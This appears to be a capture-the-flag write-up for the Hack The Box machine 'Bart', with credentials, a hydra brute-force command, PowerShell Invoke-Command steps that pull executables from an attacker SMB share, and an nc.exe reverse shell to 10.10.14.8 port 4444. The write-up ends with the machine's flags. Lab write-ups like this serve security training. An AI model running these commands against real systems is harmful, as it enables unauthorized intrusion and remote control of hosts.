Difficulty : Medium
 
OS: Windows
 
Web Technology Used:

Programming → PHP 

Web Server → IIS 10.0
 
IP: 10.10.10.81

Sub Domains: forum.bart.htb monitor.bart.htb internal-01.bart.htb
 
USERS:

Samantha Brown

Daniel Simmons

Robert Hilton

Harvey Potter
 
CREDENTIAL:
monitor.bart.htb→ harvey : potter

internal-01.bart.htb→ harvey : Password1

Brute Force Attack: hydra -l harvey -P /usr/share/wordlists/rockyou.txt -u internal-01.bart.htb http-get-form "/simple_chat/login_form.php:username=^USER^&password=^PASS^&submit=Login:F=Invalid Username or Password" -t 64
 
ATTACK AND ENUM VECTORS:
80 → HTTP → Wordpress 4.8.2
 
NMAP OR RUSTSCAN:

PORT   STATE SERVICE REASON          VERSION

80/tcp open  http    syn-ack ttl 127 Microsoft IIS httpd 10.0

| http-methods: 

|   Supported Methods: OPTIONS TRACE GET HEAD POST

|_  Potentially risky methods: TRACE

|_http-server-header: Microsoft-IIS/10.0

|_http-favicon: Unknown favicon MD5: 50465238F8A85D0732CBCC8EB04920AA

|_http-title: Did not follow redirect to http://forum.bart.htb/
 
 
NIKTO / CMS /WEB RESULTS:
 
[+] NIKTO:
 
[+] WFUZZ:
 
[+] FILES:
 
[+] DIRECTORIES:
 
Vulnerabilities: User Agent → Log Poisoning

![1](https://user-images.githubusercontent.com/74914981/184524875-184069cb-61b7-448a-995a-cdbfc7aa17c9.png)

Get A Shell : Using Powershell 

![2](https://user-images.githubusercontent.com/74914981/184524882-ff226088-f960-4c98-8dc8-afa005559bc5.png)

![3](https://user-images.githubusercontent.com/74914981/184524888-0fcb1fc2-4011-4dc4-8ce0-655418c0e0db.png)

![4](https://user-images.githubusercontent.com/74914981/184524894-20e73b40-0348-48d1-a607-2cf6653cf19d.png)

 
PRIV-ESC:

Run the WinPeas.exe

# impacket-smbserver vikas `pwd`

PS :> & '[\\10.10.14.8\vikas\winPeas.exe](file://10.10.14.8/vikas/winPeas.exe)' 

Administrator : 3130438f31186fbaf962f407711faddb

$cred = ConvertTo-SecureString "3130438f31186fbaf962f407711faddb" -AsPlainText -Force

$credential = New-Object System.Management.Automation.PSCredential ("local\Administrator", $cred)

Invoke-Command -ComputerName localhost -ScriptBlock {whoami} -Credential $credential

Invoke-Command -ComputerName localhost -ScriptBlock {& '[\\10.10.14.8\vikas\reverse.exe](file://10.10.14.8/vikas/reverse.exe)'} -Credential $credential

Copy-Item “[\\10.10.14.8\vikas\reverse.exe](file://10.10.14.8/vikas/reverse.exe)" -Destination reverse.exe

Invoke-Command -ComputerName localhost -ScriptBlock {Start-Process 'C:\Users\Public\tmp\reverse.exe} -Credential $credential

![5](https://user-images.githubusercontent.com/74914981/184524913-0de14b20-2abc-4055-bc69-ac70b28fb2eb.png)

![image](https://user-images.githubusercontent.com/74914981/184525087-02dfd7ed-df86-44bc-a7b1-377d32857561.png)

![image](https://user-images.githubusercontent.com/74914981/184525097-0006dff3-5eb7-47eb-bd64-5d7429c922ba.png)

![image](https://user-images.githubusercontent.com/74914981/184525108-b7538013-5aa6-4c21-8b19-17edd4582ea1.png)

![image](https://user-images.githubusercontent.com/74914981/184525128-6325c21d-5dd9-4897-af03-447e8e5898cf.png)


Invoke-Command -ComputerName localhost -ScriptBlock {& '[\\10.10.14.8\vikas\nc.exe](file://10.10.14.8/vikas/nc.exe)' 10.10.14.8 4444 -e cmd.exe} -

Credential $credential

After that we got a admin shell

user.txt → 4392158588592ec9015894aac64bcbbb

root.txt → e77b7044b2727eadf248c3ef855adef4
